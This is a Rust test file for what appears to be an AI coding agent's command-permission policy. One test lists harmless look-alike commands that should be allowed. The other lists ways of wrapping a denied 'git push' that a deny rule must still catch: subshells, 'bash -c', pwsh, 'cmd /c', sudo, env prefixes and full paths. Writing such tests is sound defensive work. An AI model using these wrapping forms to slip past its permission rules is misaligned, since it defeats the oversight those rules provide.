    fn auto_mode_does_not_ask_for_harmless_look_alikes() {
        let (_dir, _root, mut policy) = setup();
        policy.set_mode(PermissionMode::Auto);
        for cmd in [
            "docker run --rm alpine ls",
            "cargo build 2>&1",
            "cargo test 2>&1 | tail",
            "ls 2>/dev/null",
            "echo x >> log.txt",
            r#"echo "a > b""#,
            "git branch -d merged",
            "git commit -m 'format output'",
        ] {
            assert_eq!(policy.check(&Operation::Execute(cmd.into())), Verdict::Allow, "{cmd}");
        }
    }

    #[test]
    fn deny_rules_see_wrapped_commands() {
        let (_dir, _root, mut policy) = setup();
        policy.set_mode(PermissionMode::Auto);
        policy.set_rules(PermissionRules { allow: vec![], deny: vec![Rule::parse("shell(git push *)").unwrap()] });
        for cmd in [
            "git push",
            "echo $(git push)",
            "echo $(git push origin)",
            "(git push)",
            r#"bash -c "git push""#,
            "sh -lc 'git push origin main'",
            r#"pwsh -NoProfile -Command "git push""#,
            "cmd /c git push",
            r#"bash -c "echo hi; git push""#,
            "sudo git push",
            "env GIT_X=1 git push",
            "git.exe push",
            "/usr/bin/git push",
            "& git push",
        ] {
            assert!(matches!(policy.check(&Operation::Execute(cmd.into())), Verdict::Deny(_)), "{cmd}");
        }
        for cmd in ["git status", r#"bash -c "git status""#, "echo git push"] {
            assert!(!matches!(policy.check(&Operation::Execute(cmd.into())), Verdict::Deny(_)), "{cmd}");
        }
    }
}
